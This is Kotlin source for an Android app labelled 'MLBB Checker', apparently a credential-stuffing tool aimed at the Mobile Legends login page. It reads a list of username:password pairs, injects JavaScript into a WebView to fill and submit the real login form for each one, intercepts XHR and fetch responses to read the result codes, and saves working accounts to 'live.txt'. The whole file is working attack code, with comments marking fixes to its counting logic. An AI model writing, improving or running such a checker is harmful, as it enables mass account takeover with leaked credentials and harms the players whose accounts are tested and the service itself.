package com.example.mlbbchecker

import android.net.Uri
import android.os.Bundle
import android.webkit.*
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import java.io.File
import java.io.InputStreamReader

class MainActivity : ComponentActivity() {
    private lateinit var webView: WebView
    private val queue = ArrayDeque<Pair<String, String>>()
    private var busy = false
    private var uiReady = false
    private val live = mutableListOf<String>()
    private val wrong = mutableListOf<String>()
    private val die = mutableListOf<String>()
    private val other = mutableListOf<String>()
    private var currentEntry = ""
    private var processed = false  // <-- FIX: cegah double-count

    private val filePickerLauncher = registerForActivityResult(
        ActivityResultContracts.GetContent()
    ) { uri: Uri? -> if (uri != null) loadFromUri(uri) }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        webView = WebView(this); setContentView(webView)
        webView.settings.apply {
            javaScriptEnabled = true; domStorageEnabled = true
            userAgentString = "Mozilla/5.0 (Linux; Android 14; TECNO AE10 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/159.0.8154.107 Mobile Safari/537.36;UniWebView;mtakit"
        }
        webView.addJavascriptInterface(Bridge(), "AndroidBridge")
        webView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(v: WebView?, url: String?) {
                v?.evaluateJavascript(JS_INJECT, null)
                if (url?.contains("login-new") == true && !uiReady) {
                    uiReady = true
                    v?.postDelayed({ v.evaluateJavascript("showPicker()", null) }, 1500)
                }
            }
        }
        webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new")
    }

    fun doPickFile() { try { filePickerLauncher.launch("text/plain") } catch (e: Exception) {} }

    private fun loadFromUri(uri: Uri) {
        try {
            val lines = InputStreamReader(contentResolver.openInputStream(uri)).readLines()
            lines.filter { ":" in it && !it.startsWith("#") }.forEach {
                val p = it.split(":", limit = 2)
                if (p.size == 2 && p[0].isNotBlank() && p[1].isNotBlank()) queue.add(p[0] to p[1])
            }
            webView.evaluateJavascript("hidePicker();log('dimuat ${queue.size} akun');", null)
            if (queue.isEmpty()) Toast.makeText(this, "File kosong!", Toast.LENGTH_LONG).show()
            else next()
        } catch (e: Exception) { Toast.makeText(this, "Err: ${e.message}", Toast.LENGTH_LONG).show() }
    }

    private fun next() {
        val item = queue.removeFirstOrNull() ?: return selesai()
        busy = true
        processed = false  // <-- FIX: reset flag per akun
        currentEntry = "${item.first}:${item.second}"
        val esc = { s: String -> s.replace("\\", "\\\\").replace("'", "\\'") }
        webView.evaluateJavascript("doLogin('${esc(item.first)}','${esc(item.second)}')", null)
    }

    // Dipanggil dari JS (XHR response ATAU timeout) — hanya diproses 1x per akun
    private fun handleResult(code: Int) {
        if (processed) return  // <-- FIX: cegah double-count
        processed = true
        when {
            code == 0 || code == 1086 -> live.add(currentEntry)
            code == 1002 -> wrong.add(currentEntry)
            code == 1001 -> die.add(currentEntry)
            else -> other.add(currentEntry)
        }
        currentEntry = ""  // <-- FIX: clear biar timeout lama nggak nge-count ulang
        busy = false
        next()
    }

    private fun selesai() {
        val dir = getExternalFilesDir(null)
        mapOf("live.txt" to live, "wrong.txt" to wrong, "die.txt" to die, "other.txt" to other)
            .forEach { (n, l) -> if (l.isNotEmpty()) File(dir, n).writeText(l.joinToString("\n")) }
        webView.evaluateJavascript("hidePicker();log('SELESAI LIVE:${live.size} WRONG:${wrong.size} DIE:${die.size} OTHER:${other.size}');", null)
    }

    inner class Bridge {
        @JavascriptInterface fun onResult(json: String) {
            runOnUiThread {
                val code = Regex("\"code\":(-?\\d+)").find(json)?.groupValues?.get(1)?.toIntOrNull() ?: -1
                handleResult(code)
            }
        }
        @JavascriptInterface fun pickFile() { runOnUiThread { doPickFile() } }
    }

    companion object {
        private val JS_INJECT = """
function ensureLog(){var b=document.getElementById('mllog');if(!b){b=document.createElement('div');b.id='mllog';b.style='position:fixed;left:0;right:0;bottom:0;max-height:40vh;overflow:auto;background:#000;color:#0f0;font:12px monospace;padding:6px;z-index:999999;';document.body.appendChild(b);}return b;}
function log(m){var b=ensureLog();var d=document.createElement('div');d.textContent=m;b.appendChild(d);b.scrollTop=b.scrollHeight;}
function showPicker(){if(document.getElementById('mlpick'))return;var d=document.createElement('div');d.id='mlpick';d.style='position:fixed;top:0;left:0;right:0;bottom:0;background:#111;color:#fff;font:16px monospace;display:flex;flex-direction:column;align-items:center;justify-content:center;z-index:999998;';d.innerHTML='<h2 style=color:#0f0>MLBB Checker</h2><p>Pilih file list.txt</p><button style="padding:14px 28px;font-size:16px;background:#007bff;color:#fff;border:none;border-radius:8px;">PILIH FILE</button>';d.querySelector('button').onclick=function(){AndroidBridge.pickFile();};document.body.appendChild(d);}
function hidePicker(){var p=document.getElementById('mlpick');if(p)p.remove();}
var XO=XMLHttpRequest.prototype.open,XS=XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.open=function(m,u){this.__u=u;return XO.apply(this,arguments);};
XMLHttpRequest.prototype.send=function(){var s=this;s.addEventListener('load',function(){try{if(String(s.__u).indexOf('accountmtapi')>=0){var d=JSON.parse(s.responseText);log('XHR '+window.__acc+' code='+d.code+' msg='+(d.message||''));AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}}catch(e){log('XHR parse err');}});return XS.apply(this,arguments);};
var OF=window.fetch;window.fetch=async function(){var a=arguments;var r=await OF.apply(null,a);try{if(String(a[0]).indexOf('accountmtapi')>=0){var d=await r.clone().json();log('FETCH '+window.__acc+' code='+d.code);AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}}catch(e){}return r;};
function setVal(el,v){var d=Object.getOwnPropertyDescriptor(Object.getPrototypeOf(el),'value');d.set.call(el,v);el.dispatchEvent(new Event('input',{bubbles:true}));el.dispatchEvent(new Event('change',{bubbles:true}));}
function doLogin(acc,pwd,t){t=t||0;window.__acc=acc;var ins=[].slice.call(document.querySelectorAll('input'));var p=ins.filter(function(i){return i.type==='password';})[0];var u=ins.filter(function(i){return i.type!=='password';})[0];if(!u||!p){if(t<15){log('no input #'+t);setTimeout(function(){doLogin(acc,pwd,t+1);},400);}else{log('NO INPUT');AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));}return;}log('input OK');setVal(u,acc);setVal(p,pwd);var els=[].slice.call(document.querySelectorAll('button,div,span,a'));var btn=null;for(var i=0;i<els.length;i++){if(/login/i.test(els[i].textContent)&&els[i].offsetParent){btn=els[i];break;}}if(btn){log('click login');btn.click();}else if(u.form){log('submit form');u.form.requestSubmit();}else{log('NO BUTTON');AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));return;}setTimeout(function(){if(window.__acc===acc){log('TIMEOUT '+acc);AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));}},9000);}
""".trimIndent()
    }
}
